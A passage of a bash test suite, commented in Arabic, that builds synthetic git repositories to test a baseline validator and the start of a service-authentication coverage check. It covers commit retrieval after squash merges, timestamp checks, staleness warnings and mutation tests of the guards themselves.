# محرفاً · قفلٌ · حزمةٌ · CI · بوّابةٌ · سجلُّ مخاطرَ)، ثمَّ يُولَّد أساسُه بالمولِّدِ
# نفسِه فيصير الحيُّ مطابقاً بالبناءِ لا بالحظِّ — وبعدَها تُطفَّر الحالاتُ واحدةً
# واحدةً. والوقتُ مُثبَّتٌ بـ`BASELINE_STAMP` فلا تصير الحالةُ كاذبةً بمرورِ الأيّام.
BASE_SRC="$REPO_ROOT/scripts/checks/validate-baseline.sh"
BASE_GEN="$REPO_ROOT/scripts/baseline.sh"

_base_root() { # _base_root <tag> [orphan:yes|no]
  local tag="$1"
  local orphan="${2:-no}"
  local R="/tmp/gov_base_$tag"
  rm -rf "$R"
  mkdir -p "$R/docs/12-testing" "$R/docs/16-progress" "$R/docs/00-rules" \
           "$R/docs/07-security" "$R/scripts/checks/lib"
  cp "$REPO_ROOT/scripts/checks/lib/baseline_canon.py" "$R/scripts/checks/lib/"
  printf 'lockfileVersion: 9.0\nimporters:\n  .: {}\n' > "$R/pnpm-lock.yaml"
  # RISK-0024 (CLM-0414): the synthetic root pins the repository's own
  # `packageManager`, so `pnpm -v` in it answers the pinned version instead of
  # whatever corepack would download for an unpinned root (exit 1 on Node 20).
  local PM; PM="$(python3 -c 'import json,sys;print(json.load(open(sys.argv[1])).get("packageManager",""))' "$REPO_ROOT/package.json")"
  printf '{"name":"synthetic","packageManager":"%s","scripts":{"typecheck":"tsc","test":"vitest"}}\n' "$PM" > "$R/package.json"
  printf 'stages:\n  - test\nunit:\n  script: echo 1\n' > "$R/.gitlab-ci.yml"
  printf '# بوّابةٌ صناعيّةٌ\n# ── 1) أوّلُ فحصٍ ───\n# ── 2) ثانيها ───\n' > "$R/scripts/checks/verify-governance.sh"
  printf 'RISK-0001 | sev:low | owner:@u | opened:2026-08-28 | review:2026-09-28 | status:open | ref:package.json | خطرٌ صناعيٌّ\n' > "$R/docs/07-security/RISK_REGISTER.md"
  printf '# صيغةُ الأساسِ — نسخةٌ صناعيّةٌ\n' > "$R/docs/12-testing/BASELINE_FORMAT.md"
  # الأساسُ المُلتزَمُ ومُخلَّفاتُ python تُستثنى في الجذرِ الصناعيِّ: تُنسَخُ **بعدَ**
  # الالتزامِ فتُقرأ الشجرةُ «مُعدَّلةً» فيُسقِطها البابُ الرابعُ بلا سببٍ مكتوبٍ.
  printf '__pycache__/\ndocs/12-testing/BASELINE.json\n' > "$R/.gitignore"
  if [[ "$orphan" == "no" ]]; then
    printf '| M0-08 | أساسٌ آليٌّ | انظر docs/12-testing/BASELINE.json |\n' > "$R/docs/16-progress/LAUNCH_EXECUTION_BOARD.md"
    printf 'مجموعةُ الأدوات: BASELINE.json\n' > "$R/docs/00-rules/VERIFY_COMMAND.md"
  else
    printf '| M0-08 | أساسٌ آليٌّ | لا إحالةَ |\n' > "$R/docs/16-progress/LAUNCH_EXECUTION_BOARD.md"
    printf 'مجموعةُ الأدوات: لا إحالةَ\n' > "$R/docs/00-rules/VERIFY_COMMAND.md"
  fi
  # RISK-0028 (CLM-0414): the verify log that feeds `dynamic` lives INSIDE the
  # tree and is committed, so `dynamic.source` is a path that can be re-read.
  mkdir -p "$R/docs/12-testing/baseline-sources"
  printf 'Test Files  7 passed (7)\nTests  99 passed (99)\nالنتيجة: 12 ناجح · 0 فاشل\n' > "$R/docs/12-testing/baseline-sources/verify.log"
  printf 'التحقّقُ الموحَّد: كلُّ الفحوصِ المُنفَّذةِ نجحت\n' >> "$R/docs/12-testing/baseline-sources/verify.log"
  # CLM-0680: يُؤرَّخُ الالتزامُ الصناعيُّ قبلَ ختمِ الأساسِ (BASELINE_STAMP) —
  # فالبابُ 4(د) يقيسُ أنّ الولادةَ لا تسبقُ الشجرةَ التي زعمَ الأساسُ قياسَها.
  ( cd "$R" && git init -q . && git add -A >/dev/null 2>&1 \
    && GIT_AUTHOR_DATE="2026-08-27T00:00:00Z" GIT_COMMITTER_DATE="2026-08-27T00:00:00Z" \
       git -c user.email=t@t -c user.name=t commit -q -m synthetic >/dev/null 2>&1 ) || true
  # السجلُّ **خارجَ** الجذرِ: ملفٌّ غيرُ مُتتبَّعٍ داخلَه يجعل الشجرةَ «مُعدَّلةً»
  # فيُسقِطها البابُ الرابعُ بلا سببٍ مكتوبٍ — وهو عيبٌ وقعَ في أوّلِ تشغيلٍ.
  local LOGF="docs/12-testing/baseline-sources/verify.log"
  PYTHONDONTWRITEBYTECODE=1 BASELINE_ROOT="$R" BASELINE_STAMP="2026-08-28T00:00:00Z" \
    bash "$BASE_GEN" --log "$LOGF" --stdout > "/tmp/gov_base_${tag}.json" 2>/dev/null
  cp "/tmp/gov_base_${tag}.json" "$R/docs/12-testing/BASELINE.json"
  printf '%s\n' "$R"
}

_base_mut() { # _base_mut <جذر> <تعبيرُ python على المتغيّر d>
  python3 - "$1/docs/12-testing/BASELINE.json" "$2" <<'PYX'
import json, sys
p = sys.argv[1]
d = json.load(open(p, encoding="utf-8"))
exec(sys.argv[2])
json.dump(d, open(p, "w", encoding="utf-8"), ensure_ascii=False, indent=2)
PYX
}

B_OK="$(_base_root ok)"
t "أساسٌ مُولَّدٌ من الشجرةِ نفسِها يمرّ" pass bash "$BASE_SRC" "$B_OK"

# RISK-0028 (CLM-0414): a dynamic source outside the tree, and a commit that does
# not resolve, are each rejected.
B_SRCOUT="$(_base_root srcout)"; _base_mut "$B_SRCOUT" 'd["dynamic"]["source"]="/tmp/verify_gone.log"'
t "مصدرُ الأرقامِ الحركيّةِ خارجَ الشجرةِ يُسقِط (RISK-0028)" fail bash "$BASE_SRC" "$B_SRCOUT"
# RISK-0028 (CLM-0414, correction by addition): `tests_passed` is a SUM over
# packages and never appears literally in a real verify log. The source must
# prove the number by recomputation — a two-package log passes, a tampered
# number fails.
B_SUM="$(_base_root sum)"
printf 'Test Files  3 passed (3)\nTests  40 passed (40)\nTest Files  4 passed (4)\nTests  59 passed (59)\nالنتيجة: 12 ناجح · 0 فاشل\nالتحقّقُ الموحَّد: كلُّ الفحوصِ المُنفَّذةِ نجحت\n' > "$B_SUM/docs/12-testing/baseline-sources/verify.log"
( cd "$B_SUM" && git add -A >/dev/null 2>&1 && git -c user.email=t@t -c user.name=t commit -q -m sum >/dev/null 2>&1 ) || true
t "مجموعُ الحزمِ غيرُ المكتوبِ حرفاً يُثبَتُ بإعادةِ الحسابِ (RISK-0028)" pass bash "$BASE_SRC" "$B_SUM"
B_TAMPER="$(_base_root tamper)"; _base_mut "$B_TAMPER" 'd["dynamic"]["tests_passed"]=98'
t "رقمُ اختباراتٍ لا يُطابقُ مجموعَ المصدرِ يُسقِط (RISK-0028)" fail bash "$BASE_SRC" "$B_TAMPER"
B_NOCOMMIT="$(_base_root nocommit)"; _base_mut "$B_NOCOMMIT" 'd["repo"]["commit"]="297a9148edf536de7324df47168119aa46186646"'
t "التزامُ الأساسِ الذي لا يُحَلُّ يُسقِط (RISK-0028)" fail bash "$BASE_SRC" "$B_NOCOMMIT"

# CLM-0538 (structural fix of the RISK-0028 recurrence): simulate a squash
# merge. The baseline records the branch commit C1; the "main" checkout has the
# same tree under a new parentless commit and no longer contains C1. The
# repository of record (a bare `origin`) keeps C1 only under refs/pull/1/head,
# as GitHub does. The gate must retrieve C1 by SHA and pass. When origin lacks
# the SHA as well, it must still fail.
_base_squash() { # _base_squash <جذر> <keep-pull-ref: yes|no>
  local R="$1" keep="$2" C1 OLD O
  C1="$(git -C "$R" rev-parse HEAD)"
  OLD="$(git -C "$R" symbolic-ref --short HEAD)"
  O="${R}.origin.git"
  rm -rf "$O"
  git clone -q --bare --no-local "$R" "$O" >/dev/null 2>&1
  git -C "$O" update-ref refs/pull/1/head "$C1"
  git -C "$O" for-each-ref --format='%(refname)' refs/heads | while read -r ref; do git -C "$O" update-ref -d "$ref"; done
  if [[ "$keep" == "no" ]]; then
    git -C "$O" update-ref -d refs/pull/1/head
    git -C "$O" reflog expire --expire=now --all >/dev/null 2>&1
    git -C "$O" gc -q --prune=now >/dev/null 2>&1
  fi
  ( cd "$R" && git checkout -q --orphan squashed && git -c user.email=t@t -c user.name=t commit -q -m squashed \
    && git branch -q -D "$OLD" && git reflog expire --expire=now --all && git gc -q --prune=now ) >/dev/null 2>&1
  git -C "$R" remote add origin "file://$O"
  git -C "$R" cat-file -e "${C1}^{commit}" 2>/dev/null && printf '  (squash fixture: C1 still local — case is not measuring retrieval)\n'
  return 0
}
B_SQUASH="$(_base_root squash)"; _base_squash "$B_SQUASH" yes
t "التزامُ الأساسِ الغائبُ بعدَ الـsquash يُسترجَعُ من origin بمعرّفِهِ فيمرّ (CLM-0538)" pass bash "$BASE_SRC" "$B_SQUASH"
B_SQGONE="$(_base_root sqgone)"; _base_squash "$B_SQGONE" no
t "التزامُ الأساسِ الغائبُ محلّيّاً وفي origin يُسقِط (CLM-0538)" fail bash "$BASE_SRC" "$B_SQGONE"
B_NOCOMMIT_O="$(_base_root nocommito)"; _base_mut "$B_NOCOMMIT_O" 'd["repo"]["commit"]="297a9148edf536de7324df47168119aa46186646"'
git clone -q --bare --no-local "$B_NOCOMMIT_O" "${B_NOCOMMIT_O}.origin.git" >/dev/null 2>&1; git -C "$B_NOCOMMIT_O" remote add origin "file://${B_NOCOMMIT_O}.origin.git"
t "التزامٌ لا وجودَ له يُسقِطُ ولو وُجدَ origin (CLM-0538)" fail bash "$BASE_SRC" "$B_NOCOMMIT_O"

# CLM-0680 (RISK-0011 — الأجزاءُ غيرَ القراريّةِ): سلامةُ `generated_at` واتّساقُه
# معَ الشجرةِ التي زعمَ الأساسُ قياسَها. ليسَ سياسةَ قِدَمٍ (قرارُ المالكِ — M0-08)
# بل فهمُ الطابعِ وعدمُ استقبالِه وعدمُ سبقِهِ لالتزامِهِ — وكلُّ فرعٍ يُحيَّدُ يُثبَتُ
# ضروريَّهُ بطفرةٍ تُمرِّرُ العيبَ تحتَ الحارسِ المُطفَّرِ.
B_GENBAD="$(_base_root genbad)"; _base_mut "$B_GENBAD" 'd["generated_at"]="ليس طابعاً زمنياً"'
t "طابعُ ولادةٍ غيرُ مفهومٍ يُسقِط (RISK-0011)" fail bash "$BASE_SRC" "$B_GENBAD"
B_GENFUT="$(_base_root genfut)"; _base_mut "$B_GENFUT" 'd["generated_at"]="2030-01-01T00:00:00Z"'
t "طابعُ ولادةٍ في المستقبلِ يُسقِط (RISK-0011)" fail bash "$BASE_SRC" "$B_GENFUT"
B_GENEARLY="$(_base_root genearly)"; _base_mut "$B_GENEARLY" 'd["generated_at"]="2026-08-26T00:00:00Z"'
t "أساسٌ يسبقُ زمنَ التزامِهِ يُسقِط (RISK-0011)" fail bash "$BASE_SRC" "$B_GENEARLY"

_base_src_mut() { # _base_src_mut <tag> <جذر> — حارسٌ مُطفَّرٌ داخلَ الجذرِ الصناعيِّ
  # (حتى يجدَ مكتباتِهِ هناكَ) — وكلُّ طفرةٍ تُحيِّدُ فحصاً فتُمرِّرُ العيبَ.
  local R="$2" M="$2/scripts/checks/validate-baseline.sh"
  # الحارسُ يحلُّ المولِّدَ ومكتباتِهِ من موضعِهِ هو — فتُنسَخُ إليهِ في الجذرِ الصناعيِّ
  cp "$REPO_ROOT/scripts/checks/lib/baseline_commit.py" "$R/scripts/checks/lib/" 2>/dev/null || true
  cp "$REPO_ROOT/scripts/baseline.sh" "$R/scripts/baseline.sh" 2>/dev/null || true
  chmod +x "$R/scripts/baseline.sh" 2>/dev/null || true
  python3 - "$BASE_SRC" "$M" "$1" <<'PYM'
import sys
src, dst, tag = sys.argv[1], sys.argv[2], sys.argv[3]
MUT = {
  "parse":   ('gen_dt = _dt.fromisoformat(gen.replace("Z", "+00:00"))', 'gen_dt = _dt.now(_tz.utc) if gen else None'),
  "future":  ('if gen_dt > _dt.now(_tz.utc) + _td(minutes=5):', 'if False:'),
  "consist": ('if gen_dt < _cdt:', 'if False:'),
}
old, new = MUT[tag]
s = open(src, encoding="utf-8").read()
assert old in s, "anchor missing: " + old
open(dst, "w", encoding="utf-8").write(s.replace(old, new, 1))
PYM
  bash "$M" "$R"
}
t "طفرة (تحييدُ فحصِ فهمِ الطابعِ): حارسٌ بلا فحصِ الصيغةِ يمرُّ بالعيبِ (RISK-0011)" pass _base_src_mut parse "$B_GENBAD"
t "طفرة (تحييدُ فحصِ المستقبلِ): حارسٌ يقبلُ طابعاً مستقبليّاً (RISK-0011)" pass _base_src_mut future "$B_GENFUT"
t "طفرة (تحييدُ فحصِ الاتّساقِ): حارسٌ لا يقارنُ بالتزامِ الشجرةِ (RISK-0011)" pass _base_src_mut consist "$B_GENEARLY"


# M0-08 · CLM-0686 — «إنذارُ القِدَمِ فقط» (قرارُ المالكِ 2026-10-25 · 96 ساعةً): الإنذارُ
# يظهرُ فوقَ العتبةِ ويغيبُ تحتَها، ولا يُسقِطُ أبداً. الزمنُ المرجعيُّ مُثبَّتٌ
# بـBASELINE_VALIDATE_NOW فلا تصيرُ الحالةُ كاذبةً بمرورِ الأيّام.
_base_warn() { # _base_warn <yes|no> <جذر> <now> [عتبة] [حارس] — نجاحٌ = rc 0 ووجودُ الإنذارِ كما يُتوقَّع
  local want="$1" R="$2" now="$3" th="${4:-}" g="${5:-$BASE_SRC}" out rc
  if [[ -n "$th" ]]; then
    out="$(BASELINE_VALIDATE_NOW="$now" BASELINE_STALENESS_WARN_HOURS="$th" bash "$g" "$R" 2>&1)"; rc=$?
  else
    out="$(BASELINE_VALIDATE_NOW="$now" bash "$g" "$R" 2>&1)"; rc=$?
  fi
  (( rc == 0 )) || { printf '%s\n' "$out"; return 1; }
  if grep -q 'إنذارُ قِدَمٍ' <<< "$out"; then [[ "$want" == yes ]]; else [[ "$want" == no ]]; fi
}
B_AGE="$(_base_root agewarn)"
t "أساسٌ عمرُه 4 س: لا إنذارَ ولا إسقاطَ (M0-08)" pass _base_warn no "$B_AGE" "2026-08-28T04:00:00Z"
t "أساسٌ عمرُه 120 س: إنذارٌ يظهرُ ولا يُسقِط (M0-08)" pass _base_warn yes "$B_AGE" "2026-09-02T00:00:00Z"
t "عتبةٌ مخصَّصةٌ 2 س تُنذِرُ عندَ 4 س (M0-08)" pass _base_warn yes "$B_AGE" "2026-08-28T04:00:00Z" 2
t "عتبةٌ غيرُ صالحةٍ تعودُ إلى 96 س ولا تُسقِط (M0-08)" pass _base_warn no "$B_AGE" "2026-08-28T04:00:00Z" "-5"
_base_warn_mut() { # _base_warn_mut <tag> <yes|no> <جذر> <now>
  local R="$3" M="$3/scripts/checks/validate-baseline.sh"
  cp "$REPO_ROOT/scripts/checks/lib/baseline_commit.py" "$R/scripts/checks/lib/" 2>/dev/null || true
  cp "$REPO_ROOT/scripts/baseline.sh" "$R/scripts/baseline.sh" 2>/dev/null || true
  chmod +x "$R/scripts/baseline.sh" 2>/dev/null || true
  python3 - "$BASE_SRC" "$M" "$1" <<'PYM'
import sys
src, dst, tag = sys.argv[1], sys.argv[2], sys.argv[3]
MUT = {
  "silent": ('if _age_h > _warn_h:', 'if False:'),
  "gate":   ('print("N|⚠ إنذارُ قِدَمٍ (لا يُسقِط)', 'problems.append("⚠ إنذارُ قِدَمٍ (لا يُسقِط)'),
  "fixed":  ('_fixed = _os.environ.get("BASELINE_VALIDATE_NOW", "").strip()', '_fixed = ""'),
}
old, new = MUT[tag]
s = open(src, encoding="utf-8").read()
assert old in s, "anchor missing: " + old
open(dst, "w", encoding="utf-8").write(s.replace(old, new, 1))
PYM
  _base_warn "$2" "$R" "$4" "" "$M"
}
t "طفرة (إسكاتُ الإنذارِ): أساسٌ قديمٌ يمرُّ بلا إنذارٍ فتُكشَف (M0-08)" fail _base_warn_mut silent yes "$B_AGE" "2026-09-02T00:00:00Z"
t "طفرة (تحويلُ الإنذارِ إلى بوّابةٍ بلا اعتمادٍ) تُكشَف (M0-08)" fail _base_warn_mut gate yes "$B_AGE" "2026-09-02T00:00:00Z"
t "طفرة (تجاهلُ الزمنِ المثبَّتِ) تُكشَف: الحالةُ تتغيّرُ بمرورِ الأيّام (M0-08)" fail _base_warn_mut fixed no "$B_AGE" "2026-08-28T04:00:00Z"


# ── البابُ 1: الصيغةُ والاتّساقُ الذاتيُّ ──────────────────────────────────
B_NOFILE="$(_base_root nofile)"; rm -f "$B_NOFILE/docs/12-testing/BASELINE.json"
t "غيابُ الأساسِ المُلتزَمِ يُسقِط" fail bash "$BASE_SRC" "$B_NOFILE"

B_BADJSON="$(_base_root badjson)"; printf 'ليس JSON\n' > "$B_BADJSON/docs/12-testing/BASELINE.json"
t "أساسٌ ليس JSON صالحاً يُسقِط" fail bash "$BASE_SRC" "$B_BADJSON"

B_SCHEMA="$(_base_root schema)"; _base_mut "$B_SCHEMA" 'd["schema"]="wasla.baseline/v99"'
t "مُعرِّفُ صيغةٍ مخالفٌ يُسقِط" fail bash "$BASE_SRC" "$B_SCHEMA"

B_MISS="$(_base_root misscounter)"; _base_mut "$B_MISS" 'd["static"].pop("ci_jobs")'
t "عدَّادٌ ساكنٌ محذوفٌ يُسقِط" fail bash "$BASE_SRC" "$B_MISS"

B_TYPE="$(_base_root badtype)"; _base_mut "$B_TYPE" 'd["static"]["packages"]="أربعون"'
t "عدَّادٌ ليس عدداً صحيحاً يُسقِط" fail bash "$BASE_SRC" "$B_TYPE"

B_NOENV="$(_base_root noenv)"; _base_mut "$B_NOENV" 'd["env"]["node"]=""'
t "بيئةٌ بلا إصدارِ node تُسقِط" fail bash "$BASE_SRC" "$B_NOENV"

B_HAND="$(_base_root handedited)"; _base_mut "$B_HAND" 'd["static"]["test_files_tracked"]=999'
t "عدَّادٌ حُرِّر بيدٍ بلا إعادةِ بصمٍ يُسقِط (البصمةُ تكشفه)" fail bash "$BASE_SRC" "$B_HAND"

B_FP="$(_base_root badfp)"; _base_mut "$B_FP" 'd["fingerprint"]="sha256:"+"0"*64'
t "بصمةٌ مُلفَّقةٌ تُسقِط" fail bash "$BASE_SRC" "$B_FP"

# ── البابُ 2: لا انحدارَ صامتاً ───────────────────────────────────────────
B_REG="$(_base_root regression)"; rm -f "$B_REG/package.json"
t "حذفُ حزمةٍ من الشجرةِ يُسقِط (انحدارٌ حيٌّ ضدّ الأساسِ)" fail bash "$BASE_SRC" "$B_REG"

B_ADD="$(_base_root added)"
mkdir -p "$B_ADD/svc" && printf 'export const x=1;\n' > "$B_ADD/svc/a.test.ts"
t "إضافةُ ملفِّ اختبارٍ بلا إعادةِ توليدٍ تُسقِط" fail bash "$BASE_SRC" "$B_ADD"

B_LOCK="$(_base_root lockchange)"; printf 'lockfileVersion: 9.0\n# تغيَّر\n' > "$B_LOCK/pnpm-lock.yaml"
t "تغيُّرُ بصمةِ ملفِّ القفلِ يُسقِط" fail bash "$BASE_SRC" "$B_LOCK"

# ── البابُ 3: التكرارُ يُثبَت لا يُدَّعى ────────────────────────────────────
B_VOL="$(_base_root volatile)"
_base_mut "$B_VOL" 'd["generated_at"]="2026-08-28T01:00:00Z"; d["env"]["python"]="0.0.0"'
t "تغيُّرُ الوقتِ والبيئةِ وحدَهما لا يُسقِط (وإلّا استحالَ التكرارُ)" pass bash "$BASE_SRC" "$B_VOL"

# ── البابُ 4: لا أساسَ يتيماً ولا مُجمِّلاً ─────────────────────────────────
B_NOFMT="$(_base_root nofmt)"; rm -f "$B_NOFMT/docs/12-testing/BASELINE_FORMAT.md"
t "أساسٌ بلا صيغةٍ موثَّقةٍ يُسقِط" fail bash "$BASE_SRC" "$B_NOFMT"

B_ORPH="$(_base_root orphan yes)"
t "أساسٌ لا تُحيل إليه اللوحةُ ولا أمرُ التحقّقِ يُسقِط" fail bash "$BASE_SRC" "$B_ORPH"

B_NODYN="$(_base_root nodyn)"
PYTHONDONTWRITEBYTECODE=1 BASELINE_ROOT="$B_NODYN" BASELINE_STAMP="2026-08-28T00:00:00Z" \
  bash "$BASE_GEN" --stdout > /tmp/gov_base_nodyn2.json 2>/dev/null
cp /tmp/gov_base_nodyn2.json "$B_NODYN/docs/12-testing/BASELINE.json"
t "أساسٌ بلا أرقامٍ حركيّةٍ مقيسةٍ يُسقِط (measured=false)" fail bash "$BASE_SRC" "$B_NODYN"

# حكمُ التحقّقِ يُشترط **تسجيلُه** لا خُضرتُه: شرطُ الخُضرةِ حلقةٌ مفرغةٌ لا
# تُكسَر إلّا بتلفيقٍ — وقعت فعلاً في M0-08 (انظر رأسَ الحارس).
B_FAILSUITE="$(_base_root failsuite)"; _base_mut "$B_FAILSUITE" 'd["dynamic"]["governance_suite_failed"]=1'
t "أساسٌ مُثبَّتٌ على حزمةٍ فيها إخفاقٌ مُسجَّلٌ يمرّ (لا حلقةَ مفرغةً)" pass bash "$BASE_SRC" "$B_FAILSUITE"

B_NOGSF="$(_base_root nogsf)"; _base_mut "$B_NOGSF" 'd["dynamic"]["governance_suite_failed"]=None'
t "عددُ إخفاقاتِ الحزمةِ غيرُ مُسجَّلٍ يُسقِط" fail bash "$BASE_SRC" "$B_NOGSF"

B_NOTPASS="$(_base_root notpassed)"; _base_mut "$B_NOTPASS" 'd["dynamic"]["verify_overall"]=None'
t "حكمُ التحقّقِ مجهولاً يُسقِط" fail bash "$BASE_SRC" "$B_NOTPASS"

# R-122-1 · R-122-2 (CLM-0845): سجلُّ مُشغِّلٍ ملوَّنٌ غيرُ مُتتبَّعٍ داخلَ الشجرةِ
# يُعَدُّ كما هو، ولا يجعلُ الشجرةَ «مُعدَّلةً»؛ وملفٌّ آخرُ غيرُ مُتتبَّعٍ يبقى تعديلاً.
B_ANSI="$(_base_root ansilog)"
printf '\033[2m Test Files \033[22m \033[1m\033[32m7 passed\033[39m\033[22m\033[90m (7)\033[39m\n\033[2m      Tests \033[22m \033[1m\033[32m99 passed\033[39m\033[22m\033[90m (99)\033[39m\nالنتيجة: 12 ناجح · 0 فاشل\n\033[32m✓ التحقّقُ الموحَّد: كلُّ الفحوصِ المُنفَّذةِ نجحت.\033[0m\n' \
  > "$B_ANSI/docs/12-testing/baseline-sources/run-ansi.log"
_base_gen_ansi() { # _base_gen_ansi <root> — يولِّدُ من السجلِّ الملوَّنِ غيرِ المُتتبَّع
  PYTHONDONTWRITEBYTECODE=1 BASELINE_ROOT="$1" BASELINE_STAMP="2026-08-28T00:00:00Z" \
    bash "$BASE_GEN" --log docs/12-testing/baseline-sources/run-ansi.log --stdout 2>/dev/null
}
_base_gen_ansi "$B_ANSI" > /tmp/gov_base_ansi.json
t "سجلٌّ ملوَّنٌ (ANSI) يُعَدُّ: 99 اختباراً و7 ملفّات" pass python3 -c 'import json,sys;d=json.load(open(sys.argv[1]))["dynamic"];sys.exit(0 if (d["tests_passed"],d["test_files_executed"],d["verify_overall"])==(99,7,"passed") else 1)' /tmp/gov_base_ansi.json
t "سجلُّ --log غيرُ المُتتبَّعِ لا يجعلُ الشجرةَ مُعدَّلة" pass python3 -c 'import json,sys;r=json.load(open(sys.argv[1]))["repo"];sys.exit(0 if (r["dirty"],r["dirty_files"])==(False,0) else 1)' /tmp/gov_base_ansi.json
cp /tmp/gov_base_ansi.json "$B_ANSI/docs/12-testing/BASELINE.json"
t "أساسٌ من سجلٍّ ملوَّنٍ غيرِ مُتتبَّعٍ يجتازُ البابَ الرابع" pass bash "$BASE_SRC" "$B_ANSI"
printf 'x\n' > "$B_ANSI/stray.txt"
_base_gen_ansi "$B_ANSI" > /tmp/gov_base_ansi2.json
t "ملفٌّ آخرُ غيرُ مُتتبَّعٍ يبقى تعديلاً يُعَدّ" pass python3 -c 'import json,sys;r=json.load(open(sys.argv[1]))["repo"];sys.exit(0 if (r["dirty"],r["dirty_files"])==(True,1) else 1)' /tmp/gov_base_ansi2.json

B_DIRTY="$(_base_root dirtyreason)"
_base_mut "$B_DIRTY" 'd["repo"]["dirty"]=True; d["repo"]["dirty_files"]=3; d["repo"]["dirty_reason"]=""'
t "شجرةٌ مُعدَّلةٌ بلا سببٍ مكتوبٍ تُسقِط" fail bash "$BASE_SRC" "$B_DIRTY"

B_DIRTYOK="$(_base_root dirtyok)"
_base_mut "$B_DIRTYOK" 'd["repo"]["dirty"]=True; d["repo"]["dirty_files"]=3; d["repo"]["dirty_reason"]="نسخةُ اختبارٍ صناعيّةٌ"'
t "شجرةٌ مُعدَّلةٌ بسببٍ مُعلَنٍ تمرّ" pass bash "$BASE_SRC" "$B_DIRTYOK"

printf '\n\033[1m[م] تغطيةُ إنفاذِ هويّةِ الخدمة (M1-03)\033[0m\n'
# الحارسُ يقرأُ قرصاً محضاً: ملفّاتُ عملاءَ صادرين + سجلٌّ + ملفُّ تطبيقِ الحدّ.
# فيُبنى جذرٌ صناعيٌّ صغيرٌ بثلاثةِ عملاءَ وسجلٍّ صادقٍ، ثمَّ تُطفَّرُ الحالاتُ
# واحدةً واحدةً. والنسخةُ الحقيقيّةُ من الحارسِ تُنسَخُ إلى الجذرِ لأنّه يستنبطُ
# جذرَ المستودعِ من موضعِ نفسِه.
SAC_SRC="$REPO_ROOT/scripts/checks/validate-service-auth-coverage.sh"

_sac_root() { # _sac_root <tag>
  local R="/tmp/gov_sac_$1"
  rm -rf "$R"
  mkdir -p "$R/scripts/checks/lib" "$R/docs/07-security" \
           "$R/services/matching/src/http" "$R/services/matching/src/infrastructure" \
           "$R/services/matching/contracts" \
           "$R/services/dispatch/src/infrastructure" \
           "$R/packages/service-auth/src"
  cp "$SAC_SRC" "$R/scripts/checks/"
  # البابُ 10 منطقُهُ في مِلفٍّ مستقلٍّ يُنسَخُ معَ الحارسِ — وغيابُهُ إخفاقٌ
  # مقصودٌ (حالةُ طفرةٍ أدناهُ تُثبِتُه)، فلا يُتخطّى بابٌ بحذفِ مِلفِّه.
  cp "$REPO_ROOT/scripts/checks/lib/ingress_boundary_gate.sh" "$R/scripts/checks/lib/"
  # والبابُ 10 يقرأُ سجلَّ المخاطرِ ليرفضَ دَيناً بخطرٍ مُقفَلٍ أو غيرِ قائمٍ.
  cat > "$R/docs/07-security/RISK_REGISTER.md" <<'RR'
# سجلُّ مخاطرَ صناعيٌّ
```text
RISK-9001 | sev:high | owner:@synthetic | opened:2026-09-17 | review:2026-10-17 | status:open | ref:docs/07-security/SERVICE_AUTH_ENFORCEMENT.md | خطرٌ صناعيٌّ مفتوحٌ.
RISK-9002 | sev:low | owner:@synthetic | opened:2026-09-17 | review:2026-10-17 | status:closed | ref:docs/07-security/SERVICE_AUTH_ENFORCEMENT.md | خطرٌ صناعيٌّ مُقفَلٌ.
```
RR
  # البابُ 9 يقرأُ اسمَ الترويسةِ من الشفرةِ لا من نصٍّ مكتوبٍ فيه، ويقرأُ
  # العقدَ المنشورَ للحدِّ المفروضِ — فيُبنى الموضعانِ في الجذرِ الصناعيِّ.
  printf 'export const SERVICE_AUTH_HEADER = "x-wasla-service-auth";\n' \
    > "$R/packages/service-auth/src/http.ts"
  printf 'openapi: 3.1.0\npaths:\n  /matching/candidates:\n    post:\n      operationId: evaluate\n' \
    > "$R/services/matching/contracts/api.openapi.yml"
  # ويحملُ العميلُ نداءً خامّاً (`fetch(`) كما في المستودعِ الحقيقيِّ، فالبابُ 7
  # يعدُّ المُنادينَ ويُسقِطُ جذراً لا مُناديَ فيهِ (موضعٌ لا وجودَ له).
  printf 'export class HttpMatchingPort { constructor(o) { this.signRequest = o.signRequest; } async go() { return fetch("http://x"); } }\n' \
    > "$R/services/dispatch/src/infrastructure/http-matching.ts"
  printf 'export class HttpGeographyPort {}\n' \
    > "$R/services/matching/src/infrastructure/http-geography.ts"
  printf 'registerServiceIdentity(app, wiring);\n' > "$R/services/matching/src/http/app.ts"
  # والحدُّ المُعلَنُ مفروضاً له ملفُّ هويّةٍ في موضعِه — كما في المستودعِ الحقيقيِّ.
  # (بلا ثابتِ صلاحيّاتٍ مُصدَّرٍ، فلا يُطلَبُ منه جدولٌ في البابِ 6.)
  printf 'export function registerServiceIdentity() {}\n' \
    > "$R/services/matching/src/http/service-identity.ts"
  cat > "$R/docs/07-security/SERVICE_AUTH_ENFORCEMENT.md" <<'MD'
# سجلٌّ صناعيّ
<!-- coverage-ledger:start -->
enforced: matching

| العميل | إلى | الحالة | البرهان |
|---|---|---|---|
| `services/dispatch/src/infrastructure/http-matching.ts` | matching | موقَّع | اختبارٌ صناعيّ |
| `services/matching/src/infrastructure/http-geography.ts` | geography | مؤجَّل | بوّابةُ M1-04 |
<!-- coverage-ledger:end -->

<!-- fetch-exceptions:begin -->

| الملفُّ المُستثنى | السببُ |
|---|---|

<!-- fetch-exceptions:end -->

<!-- http-wrappers:begin -->

| المكتبةُ | السببُ | مَن يستوردُها |
|---|---|---|
| — | لا مكتبةَ نداءٍ في الجذرِ الصناعيِّ. | — |

<!-- http-wrappers:end -->

<!-- contract-auth-debt:begin -->

| الحدُّ | مساراتٌ مفروضةٌ | البوّابةُ المالكةُ |
|---|---|---|
| `matching` | 2 | `M1-06` |

<!-- contract-auth-debt:end -->

<!-- unenforced-ingress:begin -->

| الحدُّ | المساراتُ (مقيسةٌ) | ملفُّ الحدِّ | العقدُ المنشورُ | الخطرُ · المالكُ |
|---|---|---|---|---|

TOTAL_ROUTES: 0

<!-- unenforced-ingress:end -->
MD
  # وجذرٌ فيهِ `package.json` بلا مكتبةِ نداءٍ — فالبابُ 8 يمرُّ بصفرٍ وصفرٍ.
  printf '{ "name": "synthetic", "dependencies": { "zod": "^3.0.0" } }\n' > "$R/package.json"
  printf '%s\n' "$R"
}

_sac() { bash "$1/scripts/checks/validate-service-auth-coverage.sh"; }

S_OK="$(_sac_root ok)"
t "سجلٌّ صادقٌ وحدٌّ مفروضٌ يمرّ" pass _sac "$S_OK"

# البابُ 2: العميلُ الجديدُ غيرُ المُعلَنِ — العيبُ الذي أُنشئَ الحارسُ له
S_NEW="$(_sac_root newclient)"
